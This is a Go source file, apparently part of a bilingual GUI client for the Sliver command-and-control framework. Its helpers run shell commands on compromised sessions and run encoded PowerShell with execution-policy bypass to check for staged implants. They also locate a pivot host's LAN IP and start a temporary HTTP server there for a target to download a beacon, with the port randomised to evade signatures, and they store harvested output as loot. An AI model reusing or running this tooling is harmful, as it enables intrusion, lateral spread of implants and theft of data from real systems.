package app

import (
	"encoding/base64"
	"fmt"
	"net"
	"os"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// ─── Helpers ──────────────────────────────────────────────────────────────────

// requireSession verifies the ID is a live interactive session and returns it.
// Script recipes drive the agent through immediate RPCs (Execute, Impersonate,
// …) which only work on sessions; a beacon queues tasks with delayed output and
// would look hung. Returning a clear error here beats a cryptic RPC failure.
func (a *App) requireSession(sessionID string) (*clientpb.Session, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	sessions, err := client.ListSessions(a.ctx)
	if err != nil {
		return nil, err
	}
	for _, s := range sessions {
		if s.ID == sessionID {
			return s, nil
		}
	}
	short := sessionID
	if len(short) > 8 {
		short = short[:8]
	}
	return nil, fmt.Errorf(a.uiText("agent %s is not an interactive session — Script Manager recipes need a session (a beacon queues tasks with delayed output). Interact via a session, or task the beacon from its own console", "代理 %s 不是交互会话 — 脚本管理器配方需要会话（信标会排队执行任务并延迟输出）。请通过会话交互，或在信标自己的控制台中下发任务"), short)
}

// executeShellCmd runs a shell command on the agent and returns its combined
// output plus a real error. A non-nil error means the command did not execute
// (no client, not a session, RPC failure) — callers must surface that instead of
// reporting a misleading Success. In-band output (stdout+stderr) is returned
// even on success so recipes can show what happened.
func (a *App) executeShellCmd(sessionID, cmd string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	// Resolve the session once (also rejects beacons) and pick the right shell —
	// Windows scripts need cmd.exe, Linux/macOS need /bin/sh.
	sess, err := a.requireSession(sessionID)
	if err != nil {
		return "", err
	}
	exePath := "/bin/sh"
	args := []string{"-c", cmd}
	if strings.Contains(strings.ToLower(sess.OS), "windows") {
		exePath = "cmd.exe"
		args = []string{"/c", cmd}
	}
	resp, err := client.RPC.Execute(a.ctx, &sliverpb.ExecuteReq{
		Path:    exePath,
		Args:    args,
		Output:  true,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", err
	}
	out := string(resp.Stdout)
	if len(resp.Stderr) > 0 {
		if out != "" {
			out += "\n"
		}
		out += string(resp.Stderr)
	}
	return out, nil
}

// getPivotInternalIP returns the pivot session's private LAN IPv4 — the host the
// target will wget the beacon from. It returns an error (rather than guessing a
// hardcoded address) when no private IP can be found, so the SSH-deploy chain
// fails loudly instead of silently pointing the target at the wrong host.
func (a *App) getPivotInternalIP(sessionID string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	resp, err := client.RPC.Ifconfig(a.ctx, &sliverpb.IfconfigReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", fmt.Errorf(a.uiText("ifconfig on pivot failed: %v", "在 Pivot 上执行 ifconfig 失败：%v"), err)
	}
	for _, iface := range resp.NetInterfaces {
		for _, addr := range iface.IPAddresses {
			ipStr := strings.Split(addr, "/")[0]
			ip := net.ParseIP(ipStr)
			if ip == nil || ip.To4() == nil {
				continue // skip IPv6 / unparseable
			}
			if ip.IsLoopback() || ip.IsLinkLocalUnicast() {
				continue
			}
			if ip.IsPrivate() { // 10/8, 172.16/12, 192.168/16
				return ipStr, nil
			}
		}
	}
	return "", fmt.Errorf("%s", a.uiText("no private LAN IPv4 found on the pivot session — specify the pivot IP manually", "Pivot 会话上未找到私有 LAN IPv4 — 请手动指定 Pivot IP"))
}

func filepath_Base(path string) string {
	path = strings.ReplaceAll(path, "\\", "/")
	parts := strings.Split(path, "/")
	if len(parts) > 0 && parts[len(parts)-1] != "" {
		return parts[len(parts)-1]
	}
	return path
}

func readLocalFile(path string) ([]byte, error) {
	return os.ReadFile(path)
}

// targetFileExists reports whether winPath exists on the (Windows) session. Used
// by recipes that launch a pre-staged beacon so they fail with a clear message
// instead of silently doing nothing when no implant was staged.
// Uses powershell.exe -EncodedCommand Test-Path to avoid cmd.exe CLIXML/progress-
// stream noise that was swamping the __EXISTS__ marker in the old implementation.
func (a *App) targetFileExists(sessionID, winPath string) bool {
	psScript := fmt.Sprintf(
		`if (Test-Path -LiteralPath '%s') { Write-Host '__EXISTS__' } else { Write-Host '__MISSING__' }`,
		strings.ReplaceAll(winPath, "'", "''"),
	)
	var utf16 []byte
	for _, r := range psScript {
		utf16 = append(utf16, byte(r), byte(r>>8))
	}
	enc := base64.StdEncoding.EncodeToString(utf16)
	psCmd := fmt.Sprintf("powershell.exe -ExecutionPolicy Bypass -NoProfile -EncodedCommand %s", enc)
	out, err := a.executeShellCmd(sessionID, psCmd)
	if err != nil {
		// Fallback: plain cmd.exe check
		out2, err2 := a.executeShellCmd(sessionID, fmt.Sprintf(`if exist "%s" (echo __EXISTS__) else (echo __MISSING__)`, winPath))
		if err2 != nil {
			return false
		}
		return strings.Contains(out2, "__EXISTS__")
	}
	return strings.Contains(out, "__EXISTS__")
}

// snapshotAgentIDs returns the set of current session+beacon IDs, used to detect
// a newly checked-in agent after a spawn.
func (a *App) snapshotAgentIDs() map[string]bool {
	ids := map[string]bool{}
	client, err := a.requireClient()
	if err != nil {
		return ids
	}
	if ss, e := client.RPC.GetSessions(a.ctx, &commonpb.Empty{}); e == nil {
		for _, s := range ss.Sessions {
			ids[s.ID] = true
		}
	}
	if bb, e := client.RPC.GetBeacons(a.ctx, &commonpb.Empty{}); e == nil {
		for _, b := range bb.Beacons {
			ids[b.ID] = true
		}
	}
	return ids
}

// waitForNewAgent polls sessions+beacons up to timeout for an agent whose ID is
// not in 'before', returning a short human description if one appears (empty if
// none checks in — e.g. a beacon whose interval hasn't elapsed yet).
func (a *App) waitForNewAgent(before map[string]bool, timeout time.Duration) string {
	client, err := a.requireClient()
	if err != nil {
		return ""
	}
	deadline := time.Now().Add(timeout)
	for {
		if ss, e := client.RPC.GetSessions(a.ctx, &commonpb.Empty{}); e == nil {
			for _, s := range ss.Sessions {
				if !before[s.ID] {
					return fmt.Sprintf(a.uiText("session %.8s on %s (%s)", "会话 %.8s（%s，%s）"), s.ID, s.Hostname, s.Username)
				}
			}
		}
		if bb, e := client.RPC.GetBeacons(a.ctx, &commonpb.Empty{}); e == nil {
			for _, b := range bb.Beacons {
				if !before[b.ID] {
					return fmt.Sprintf(a.uiText("beacon %.8s on %s (%s)", "信标 %.8s（%s，%s）"), b.ID, b.Hostname, b.Username)
				}
			}
		}
		if time.Now().After(deadline) {
			return ""
		}
		time.Sleep(1 * time.Second)
	}
}

// pivotHTTPPort picks a pseudo-random high port for the pivot's temporary HTTP
// server. A hardcoded port collides across repeated runs and is trivially
// signatured; a fresh port each time avoids both.
func pivotHTTPPort() int {
	return 20000 + int(time.Now().UnixNano()%40000)
}

// pivotServeCmd builds a background HTTP server command for /tmp on the pivot,
// trying python3 → python → python2 → busybox so it works regardless of what
// interpreter the host ships (not every box has python3).
func pivotServeCmd(port int) string {
	return fmt.Sprintf(
		"cd /tmp && { python3 -m http.server %d || python -m http.server %d || python2 -m SimpleHTTPServer %d || busybox httpd -f -p %d ; } >/dev/null 2>&1 &",
		port, port, port, port)
}

func (a *App) saveHarvestToLoot(sessionID, scriptName, output string) string {
	if strings.TrimSpace(output) == "" {
		return ""
	}
	client, err := a.requireClient()
	if err != nil {
		return ""
	}
	shortID := sessionID
	if len(shortID) > 8 {
		shortID = shortID[:8]
	}
	lootName := fmt.Sprintf("harvest-%s-%s-%d.txt", scriptName, shortID, time.Now().Unix())
	_, err = client.RPC.LootAdd(a.ctx, &clientpb.Loot{
		Name: lootName,
		File: &commonpb.File{
			Name: lootName,
			Data: []byte(output),
		},
	})
	if err != nil {
		return fmt.Sprintf(a.uiText("\n[!] Failed to save harvest to Loot: %v", "\n[!] 将收集结果保存到战利品库失败：%v"), err)
	}
	return fmt.Sprintf(a.uiText("\n[+] Harvest output saved to Teamserver Loot as '%s'", "\n[+] 收集输出已保存到 Teamserver 战利品库，文件名 '%s'"), lootName)
}
